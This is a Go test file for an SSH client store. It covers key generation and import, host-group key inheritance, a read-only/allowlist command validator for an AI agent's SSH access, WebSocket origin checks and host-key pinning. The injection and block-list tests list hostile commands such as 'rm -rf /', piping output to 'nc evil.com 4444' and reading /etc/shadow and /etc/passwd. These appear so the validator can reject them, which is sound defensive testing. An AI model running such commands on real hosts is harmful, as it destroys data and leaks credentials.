package sshclient

import (
	"crypto/ed25519"
	"crypto/rand"
	"encoding/pem"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"golang.org/x/crypto/ssh"
)

func TestSSHHostPersistenceKeyOnly(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	h, err := store.Add(Host{
		Name:    "Prod Node 01",
		Host:    "10.0.10.5",
		Port:    2222,
		User:    "deploy",
		KeyPath: "~/.ssh/id_ed25519",
	})
	if err != nil {
		t.Fatalf("Add: %v", err)
	}
	if h.ID == "" || h.Port != 2222 {
		t.Fatalf("unexpected host: %+v", h)
	}

	raw, err := os.ReadFile(store.filePath)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(strings.ToLower(string(raw)), "password") {
		t.Fatalf("hosts.json must never contain password fields: %s", string(raw))
	}

	// Reload
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(store2.List()) != 1 || store2.List()[0].Name != "Prod Node 01" {
		t.Fatalf("expected persisted host on reload, got %+v", store2.List())
	}
}

func TestGenerateEd25519Key(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	key, err := store.GenerateEd25519Key("Prod Deploy Key", "deploy@zenit")
	if err != nil {
		t.Fatalf("GenerateEd25519Key: %v", err)
	}
	if key.ID == "" || key.Name != "Prod Deploy Key" || !key.Managed {
		t.Fatalf("unexpected key metadata: %+v", key)
	}
	if key.Algorithm != "ssh-ed25519" {
		t.Fatalf("expected ssh-ed25519 algorithm, got %q", key.Algorithm)
	}
	if !strings.HasPrefix(key.PublicKey, "ssh-ed25519 ") || !strings.HasSuffix(key.PublicKey, " deploy@zenit") {
		t.Fatalf("unexpected public key format: %q", key.PublicKey)
	}
	if !strings.HasPrefix(key.Fingerprint, "SHA256:") {
		t.Fatalf("expected SHA256 fingerprint, got %q", key.Fingerprint)
	}

	// Verify 0600 permissions on private key file
	info, err := os.Stat(key.PrivateKeyPath)
	if err != nil {
		t.Fatalf("stat private key: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("expected private key permissions 0600, got %04o", perm)
	}

	// Verify private key parses cleanly and matches public key + fingerprint
	privRaw, err := os.ReadFile(key.PrivateKeyPath)
	if err != nil {
		t.Fatalf("read private key: %v", err)
	}
	signer, err := ssh.ParsePrivateKey(privRaw)
	if err != nil {
		t.Fatalf("ParsePrivateKey failed: %v", err)
	}
	pubParsed, comment, _, _, err := ssh.ParseAuthorizedKey([]byte(key.PublicKey))
	if err != nil {
		t.Fatalf("ParseAuthorizedKey failed: %v", err)
	}
	if comment != "deploy@zenit" {
		t.Fatalf("expected comment deploy@zenit, got %q", comment)
	}
	if ssh.FingerprintSHA256(signer.PublicKey()) != key.Fingerprint || ssh.FingerprintSHA256(pubParsed) != key.Fingerprint {
		t.Fatalf("fingerprint mismatch between private key, public key, and metadata")
	}

	// Verify private key bytes NEVER leak into ssh_keys.json
	keysJSON, err := os.ReadFile(store.keysFile)
	if err != nil {
		t.Fatalf("read ssh_keys.json: %v", err)
	}
	keysJSONStr := string(keysJSON)
	if strings.Contains(keysJSONStr, "PRIVATE KEY") {
		t.Fatalf("ssh_keys.json must NEVER contain PRIVATE KEY headers: %s", keysJSONStr)
	}
	// Check non-header lines of private key PEM are absent from ssh_keys.json
	for _, line := range strings.Split(strings.TrimSpace(string(privRaw)), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "-----") {
			continue
		}
		if strings.Contains(keysJSONStr, line) {
			t.Fatalf("ssh_keys.json leaked private key content line %q", line)
		}
	}

	// Reload from disk and verify persistence
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	reloaded, ok := store2.GetKey(key.ID)
	if !ok || reloaded.Fingerprint != key.Fingerprint {
		t.Fatalf("expected key to persist on reload, got ok=%v key=%+v", ok, reloaded)
	}

	// DeleteKey removes managed private key file
	if err := store2.DeleteKey(key.ID); err != nil {
		t.Fatalf("DeleteKey: %v", err)
	}
	if _, err := os.Stat(key.PrivateKeyPath); !os.IsNotExist(err) {
		t.Fatalf("expected managed private key file to be removed on DeleteKey, stat err=%v", err)
	}
}

func makeTestEd25519PEM(t *testing.T, comment string) (pemText string, pubLine string, fingerprint string) {
	t.Helper()
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	block, err := ssh.MarshalPrivateKey(priv, comment)
	if err != nil {
		t.Fatal(err)
	}
	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	pubStr := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(sshPub)))
	if comment != "" {
		pubStr += " " + comment
	}
	return string(pem.EncodeToMemory(block)), pubStr, ssh.FingerprintSHA256(sshPub)
}

func TestImportKeyPEMAndFilePath(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	// 1. Import via raw PEM content
	pemContent, _, expectedFP := makeTestEd25519PEM(t, "imported-pem@zenit")
	importedPEM, err := store.ImportKey("Imported PEM Key", pemContent, "")
	if err != nil {
		t.Fatalf("ImportKey (PEM): %v", err)
	}
	if !importedPEM.Managed {
		t.Fatalf("expected PEM-imported key to be managed")
	}
	if importedPEM.Algorithm != "ssh-ed25519" || importedPEM.Fingerprint != expectedFP {
		t.Fatalf("unexpected imported PEM key metadata: %+v", importedPEM)
	}
	info, err := os.Stat(importedPEM.PrivateKeyPath)
	if err != nil {
		t.Fatalf("stat managed imported key: %v", err)
	}
	if info.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 permissions for imported key, got %04o", info.Mode().Perm())
	}

	// Ensure PEM bytes did not leak into ssh_keys.json
	keysJSON, err := os.ReadFile(store.keysFile)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(keysJSON), "PRIVATE KEY") {
		t.Fatalf("ssh_keys.json leaked private key marker after PEM import")
	}

	// 2. Import via existing local file path (with companion .pub file)
	extDir := t.TempDir()
	extPath := filepath.Join(extDir, "id_ed25519_ext")
	extPEM, extPub, extFP := makeTestEd25519PEM(t, "external-file@zenit")
	if err := os.WriteFile(extPath, []byte(extPEM), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(extPath+".pub", []byte(extPub+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	importedFile, err := store.ImportKey("External Local Key", "", extPath)
	if err != nil {
		t.Fatalf("ImportKey (file path): %v", err)
	}
	if importedFile.Managed {
		t.Fatalf("expected file-path imported key to be unmanaged")
	}
	if importedFile.PrivateKeyPath != extPath {
		t.Fatalf("expected PrivateKeyPath=%q, got %q", extPath, importedFile.PrivateKeyPath)
	}
	if importedFile.Fingerprint != extFP {
		t.Fatalf("expected fingerprint %q, got %q", extFP, importedFile.Fingerprint)
	}
	if !strings.Contains(importedFile.PublicKey, "external-file@zenit") {
		t.Fatalf("expected companion .pub comment to be preserved, got %q", importedFile.PublicKey)
	}

	// Deleting unmanaged key must NOT remove the external file on disk
	if err := store.DeleteKey(importedFile.ID); err != nil {
		t.Fatalf("DeleteKey (unmanaged): %v", err)
	}
	if _, err := os.Stat(extPath); err != nil {
		t.Fatalf("unmanaged external key file should not be deleted: %v", err)
	}

	// Invalid PEM must be rejected
	if _, err := store.ImportKey("Broken Key", "not-a-valid-pem", ""); err == nil {
		t.Fatalf("expected error for invalid PEM input")
	}
}

func TestUpsertGroupAndResolveHostKeyPathInheritance(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	groupKey, err := store.GenerateEd25519Key("Daemon Group Key", "daemon@zenit")
	if err != nil {
		t.Fatal(err)
	}
	hostKey, err := store.GenerateEd25519Key("Dedicated Host Key", "host@zenit")
	if err != nil {
		t.Fatal(err)
	}

	// Host without KeyID (should inherit group's DefaultKeyID once added to group)
	hInherit, err := store.Add(Host{
		Name:    "Daemon Node A",
		Host:    "10.0.20.1",
		Port:    22,
		User:    "zenit",
		KeyPath: "~/.ssh/fallback_key",
	})
	if err != nil {
		t.Fatal(err)
	}

	// Host with explicit KeyID (should override group's DefaultKeyID)
	hExplicit, err := store.Add(Host{
		Name:  "Daemon Node B",
		Host:  "10.0.20.2",
		Port:  22,
		User:  "zenit",
		KeyID: hostKey.ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	// Host outside any group with only KeyPath
	hFallback, err := store.Add(Host{
		Name:    "Standalone Node",
		Host:    "10.0.20.3",
		Port:    22,
		User:    "root",
		KeyPath: "/tmp/custom_id_ed25519",
	})
	if err != nil {
		t.Fatal(err)
	}

	grp, err := store.UpsertGroup(SSHGroup{
		Name:         "Daemon Nodes",
		Description:  "Production game-server daemons",
		DefaultKeyID: groupKey.ID,
		HostIDs:      []string{hInherit.ID, hExplicit.ID},
		AccessMode:   AccessReadOnly,
	})
	if err != nil {
		t.Fatalf("UpsertGroup: %v", err)
	}
	if grp.ID == "" || grp.AccessMode != AccessReadOnly {
		t.Fatalf("unexpected group: %+v", grp)
	}

	// Reload hInherit so its synced GroupIDs are reflected
	reloadedInherit, ok := store.Get(hInherit.ID)
	if !ok {
		t.Fatal("host not found")
	}
	if len(reloadedInherit.GroupIDs) != 1 || reloadedInherit.GroupIDs[0] != grp.ID {
		t.Fatalf("expected host GroupIDs to sync with UpsertGroup, got %+v", reloadedInherit.GroupIDs)
	}

	// 1. Inherited key from group's DefaultKeyID
	resolvedPath, label := store.ResolveHostKeyPath(reloadedInherit)
	if resolvedPath != groupKey.PrivateKeyPath {
		t.Fatalf("expected inherited group key path %q, got %q", groupKey.PrivateKeyPath, resolvedPath)
	}
	if !strings.Contains(label, groupKey.Name) || !strings.Contains(label, grp.Name) {
		t.Fatalf("expected label to reference group key and group name, got %q", label)
	}

	// 2. Host with explicit KeyID overrides group's DefaultKeyID
	reloadedExplicit, _ := store.Get(hExplicit.ID)
	explicitPath, explicitLabel := store.ResolveHostKeyPath(reloadedExplicit)
	if explicitPath != hostKey.PrivateKeyPath || explicitLabel != hostKey.Name {
		t.Fatalf("expected host KeyID to take precedence: got path=%q label=%q", explicitPath, explicitLabel)
	}

	// 3. Fallback to Host.KeyPath when neither KeyID nor group DefaultKeyID is present
	fallbackPath, _ := store.ResolveHostKeyPath(hFallback)
	if fallbackPath != "/tmp/custom_id_ed25519" {
		t.Fatalf("expected Host.KeyPath fallback, got %q", fallbackPath)
	}

	// 4. Reload from disk and verify group persistence
	store2, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	persistedGrp, ok := store2.GetGroup(grp.ID)
	if !ok || persistedGrp.DefaultKeyID != groupKey.ID || len(persistedGrp.HostIDs) != 2 {
		t.Fatalf("group did not persist cleanly: ok=%v grp=%+v", ok, persistedGrp)
	}
}

func TestCheckGroupCommandAllowed(t *testing.T) {
	roGroup := SSHGroup{
		Name:       "Prod ReadOnly",
		AccessMode: AccessReadOnly,
	}

	// Read-only MUST allow diagnostic commands
	allowedReadOnly := []string{
		"uname -a",
		"journalctl -u zenit --no-pager -n 50",
		"docker ps",
		"uptime",
		"df -h",
	}
	for _, cmd := range allowedReadOnly {
		if err := CheckGroupCommandAllowed(roGroup, cmd); err != nil {
			t.Errorf("read-only group should allow %q, got error: %v", cmd, err)
		}
	}

	// Read-only MUST block mutating commands & redirects
	blockedReadOnly := []string{
		"rm -rf /tmp/test",
		"systemctl restart zenit-daemon",
		"systemctl stop nginx",
		"echo hacked > /etc/hosts",
		"echo more >> /var/log/syslog",
		"chmod 777 /tmp/a",
		"sed -i 's/a/b/' /etc/app.conf",
	}
	for _, cmd := range blockedReadOnly {
		if err := CheckGroupCommandAllowed(roGroup, cmd); err == nil {
			t.Errorf("read-only group MUST block %q, but it was allowed", cmd)
		}
	}

	// Read-write allows service restarts, but STILL blocks global catastrophic patterns
	rwGroup := SSHGroup{
		Name:            "Staging Ops",
		AccessMode:      AccessReadWrite,
		BlockedCommands: []string{"drop database", "kubectl delete"},
	}
	if err := CheckGroupCommandAllowed(rwGroup, "systemctl restart zenit-daemon"); err != nil {
		t.Errorf("read-write group should allow systemctl restart, got: %v", err)
	}
	if err := CheckGroupCommandAllowed(rwGroup, "rm -rf /"); err == nil {
		t.Errorf("global safety rule MUST still block 'rm -rf /' in read-write mode")
	}
	if err := CheckGroupCommandAllowed(rwGroup, "psql -c 'DROP DATABASE prod'"); err == nil {
		t.Errorf("group blockedCommands MUST block 'DROP DATABASE' case-insensitively")
	}
	if err := CheckGroupCommandAllowed(rwGroup, "kubectl delete pod api-1"); err == nil {
		t.Errorf("group blockedCommands MUST block 'kubectl delete'")
	}

	// Allowlist enforcement
	allowlistGroup := SSHGroup{
		Name:            "Strict Diagnostics",
		AccessMode:      AccessReadOnly,
		AllowedCommands: []string{"journalctl ", "docker ps", "uname "},
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "journalctl -u zenit -n 20"); err != nil {
		t.Errorf("allowlisted command should pass: %v", err)
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "docker ps --format table"); err != nil {
		t.Errorf("allowlisted command should pass: %v", err)
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "cat /etc/passwd"); err == nil {
		t.Errorf("non-allowlisted command 'cat /etc/passwd' MUST be blocked")
	}
	if err := CheckGroupCommandAllowed(allowlistGroup, "   "); err == nil {
		t.Errorf("empty command MUST be rejected")
	}
}

func TestRenderAgentSSHContext(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}

	key, err := store.GenerateEd25519Key("Infra Vault Key", "infra@zenit")
	if err != nil {
		t.Fatal(err)
	}
	privRaw, err := os.ReadFile(key.PrivateKeyPath)
	if err != nil {
		t.Fatal(err)
	}

	host, err := store.Add(Host{
		Name: "Edge Node 01",
		Host: "192.168.50.10",
		Port: 2222,
		User: "ops",
	})
	if err != nil {
		t.Fatal(err)
	}

	grp, err := store.UpsertGroup(SSHGroup{
		Name:            "Edge Infrastructure",
		Description:     "EU edge relays",
		DefaultKeyID:    key.ID,
		HostIDs:         []string{host.ID},
		AccessMode:      AccessReadOnly,
		AllowedCommands: []string{"uname", "journalctl"},
		BlockedCommands: []string{"reboot"},
	})
	if err != nil {
		t.Fatal(err)
	}

	// Empty / unknown group IDs return empty string
	if got := store.RenderAgentSSHContext(nil, "ws-1", "daemon"); got != "" {
		t.Fatalf("expected empty context for nil groupIDs, got %q", got)
	}
	if got := store.RenderAgentSSHContext([]string{"sshgrp-missing"}, "ws-1", "daemon"); got != "" {
		t.Fatalf("expected empty context for unknown group, got %q", got)
	}

	ctx := store.RenderAgentSSHContext([]string{grp.ID}, "ws-42", "daemon")

	expectedSubstrings := []string{
		"Edge Infrastructure",
		grp.ID,
		"read-only",
		"ops@192.168.50.10:2222",
		key.PrivateKeyPath,
		key.Name,
		"POST /api/workspaces/ws-42/layers/daemon/ssh-exec",
		"uname",
		"reboot",
	}
	for _, want := range expectedSubstrings {
		if !strings.Contains(ctx, want) {
			t.Errorf("RenderAgentSSHContext missing %q\nFull output:\n%s", want, ctx)
		}
	}

	// Must NEVER include private key bytes or PEM header
	if strings.Contains(ctx, "PRIVATE KEY") {
		t.Fatalf("RenderAgentSSHContext must NEVER include PRIVATE KEY header")
	}
	for _, line := range strings.Split(strings.TrimSpace(string(privRaw)), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "-----") {
			continue
		}
		if strings.Contains(ctx, line) {
			t.Fatalf("RenderAgentSSHContext leaked private key line %q", line)
		}
	}
}

func TestCheckGroupCommandAllowed_ShellMetacharInjection(t *testing.T) {
	injections := []string{
		"ls; rm -rf /",
		"ls; id",
		"cat foo | sh",
		"uptime | nc evil.com 4444",
		"echo $(id)",
		"echo `id`",
		"ls > /tmp/x",
		"ls >/tmp/x",
		"cat < /etc/shadow",
		"ls\nid",
		"ls\rid",
		"uptime && id",
		"uptime || id",
		"uptime &",
		"(id)",
		"journalctl -u zenit; whoami",
		"docker ps | xargs docker rm -f",
		"uname -a $(cat /etc/passwd)",
	}

	roGroup := SSHGroup{
		Name:       "Prod ReadOnly",
		AccessMode: AccessReadOnly,
	}
	allowlistRWGroup := SSHGroup{
		Name:            "Allowlist RW",
		AccessMode:      AccessReadWrite,
		AllowedCommands: []string{"ls", "cat ", "echo ", "uptime", "journalctl ", "docker ps", "uname "},
	}

	for _, payload := range injections {
		if err := CheckGroupCommandAllowed(roGroup, payload); err == nil {
			t.Errorf("read-only group MUST block injection payload %q", payload)
		}
		if err := CheckGroupCommandAllowed(allowlistRWGroup, payload); err == nil {
			t.Errorf("allowlist group MUST block injection payload %q", payload)
		}
	}
}

func TestCheckWSOrigin(t *testing.T) {
	makeReq := func(host, origin, secFetchSite string) *http.Request {
		req, _ := http.NewRequest(http.MethodGet, "http://"+host+"/api/ssh/h1/ws", nil)
		req.Host = host
		if origin != "" {
			req.Header.Set("Origin", origin)
		}
		if secFetchSite != "" {
			req.Header.Set("Sec-Fetch-Site", secFetchSite)
		}
		return req
	}

	allowed := []*http.Request{
		makeReq("127.0.0.1:3333", "", ""),
		makeReq("127.0.0.1:3333", "", "same-origin"),
		makeReq("127.0.0.1:3333", "http://127.0.0.1:3333", "same-origin"),
		makeReq("127.0.0.1:3333", "http://localhost:3333", "same-site"),
		makeReq("localhost:3333", "http://[::1]:3333", "same-site"),
		makeReq("ops.internal.local:8443", "https://ops.internal.local:8443", "same-origin"),
	}
	for i, req := range allowed {
		if !checkWSOrigin(req) {
			t.Errorf("allowed case %d (host=%q origin=%q sec-fetch=%q) was rejected", i, req.Host, req.Header.Get("Origin"), req.Header.Get("Sec-Fetch-Site"))
		}
	}

	rejected := []*http.Request{
		makeReq("127.0.0.1:3333", "https://evil.example", "cross-site"),
		makeReq("127.0.0.1:3333", "http://127.0.0.1:9999", "same-site"),
		makeReq("127.0.0.1:3333", "http://localhost:4200", "same-site"),
		makeReq("127.0.0.1:3333", "", "cross-site"),
		makeReq("127.0.0.1:3333", "javascript:alert(1)", "cross-site"),
		makeReq("127.0.0.1:3333", "null", "cross-site"),
	}
	for i, req := range rejected {
		if checkWSOrigin(req) {
			t.Errorf("rejected case %d (host=%q origin=%q sec-fetch=%q) was unexpectedly allowed", i, req.Host, req.Header.Get("Origin"), req.Header.Get("Sec-Fetch-Site"))
		}
	}
}

func TestHostKeyVerificationTOFUAndKnownHosts(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	// Point known_hosts to an isolated non-existent file inside temp dir for clean TOFU test
	store.knownHostsPath = filepath.Join(dir, "known_hosts")

	h, err := store.Add(Host{
		Name: "App Node",
		Host: "10.0.0.10",
		Port: 22,
		User: "deploy",
	})
	if err != nil {
		t.Fatal(err)
	}

	_, pubLine1, fp1 := makeTestEd25519PEM(t, "host1")
	pub1, _, _, _, err := ssh.ParseAuthorizedKey([]byte(pubLine1))
	if err != nil {
		t.Fatal(err)
	}
	_, pubLine2, _ := makeTestEd25519PEM(t, "attacker")
	pub2, _, _, _, err := ssh.ParseAuthorizedKey([]byte(pubLine2))
	if err != nil {
		t.Fatal(err)
	}

	remote := &net.TCPAddr{IP: net.ParseIP("10.0.0.10"), Port: 22}
	cb := store.hostKeyCallback(h)

	// 1. First connection pins key (TOFU)
	if err := cb("10.0.0.10:22", remote, pub1); err != nil {
		t.Fatalf("expected TOFU first connection to succeed, got: %v", err)
	}
	updated, ok := store.Get(h.ID)
	if !ok || updated.HostKeyFingerprint != fp1 || updated.HostKey == "" {
		t.Fatalf("expected HostKey & HostKeyFingerprint to be persisted after TOFU, got %+v", updated)
	}

	// 2. Subsequent connection with same key succeeds
	if err := cb("10.0.0.10:22", remote, pub1); err != nil {
		t.Fatalf("expected matching pinned key to succeed, got: %v", err)
	}

	// 3. Subsequent connection with different key (MITM) MUST fail hard!
	if err := cb("10.0.0.10:22", remote, pub2); err == nil {
		t.Fatalf("expected MITM mismatched host key to be rejected")
	}

	// 4. known_hosts mismatch rejects even on an unpinned host!
	khFile := filepath.Join(dir, "known_hosts")
	if err := os.WriteFile(khFile, []byte("10.0.0.20 "+strings.TrimSpace(string(ssh.MarshalAuthorizedKey(pub1)))+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	h2, err := store.Add(Host{
		Name: "KnownHost Node",
		Host: "10.0.0.20",
		Port: 22,
		User: "deploy",
	})
	if err != nil {
		t.Fatal(err)
	}
	remote2 := &net.TCPAddr{IP: net.ParseIP("10.0.0.20"), Port: 22}
	cb2 := store.hostKeyCallback(h2)
	if err := cb2("10.0.0.20:22", remote2, pub2); err == nil {
		t.Fatalf("expected known_hosts key mismatch to be rejected")
	}
	if err := cb2("10.0.0.20:22", remote2, pub1); err != nil {
		t.Fatalf("expected known_hosts matching key to succeed, got: %v", err)
	}
}
